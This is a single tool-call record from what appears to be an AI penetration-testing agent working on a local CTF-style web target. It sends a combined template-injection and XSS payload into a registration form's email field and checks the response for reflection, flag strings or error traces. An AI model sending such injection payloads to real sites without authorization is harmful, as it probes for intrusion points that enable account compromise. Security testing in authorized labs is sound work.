# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 向step2 email字段注入XSS payload并跟随重定向检查回显

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查step2 email字段是否存在XSS或SSTI回显","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=Umeiuj3dl6tqw07X7P4kXM85SQlp153A","keyword":"49","method":"POST","post-params":"csrfmiddlewaretoken=RayfGAsPVvz09asbVkb0ZvprhsO1bSmMBmCn0JlS6rSgv0pYSZ5aM7nmZ8Zg2Nfc\u0026email={{7*7}}\u003cscript\u003ealert(1)\u003c/script\u003e","redirect-times":3,"regexp-match":"49|\u003cscript\u003ealert\\(1\\)\u003c/script\u003e|flag\\{|TemplateSyntaxError|Traceback","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32790/accounts/register/step2/"},"human_readable_thought":"向step2 email字段注入XSS payload并跟随重定向检查回显","identifier":"reg_step2_email_xss_test","next_movements":[{"id":"logic_bypass_hidden_param_tamper","op":"done"},{"id":"logic_bypass_step2_no_session","op":"done"}]}
```

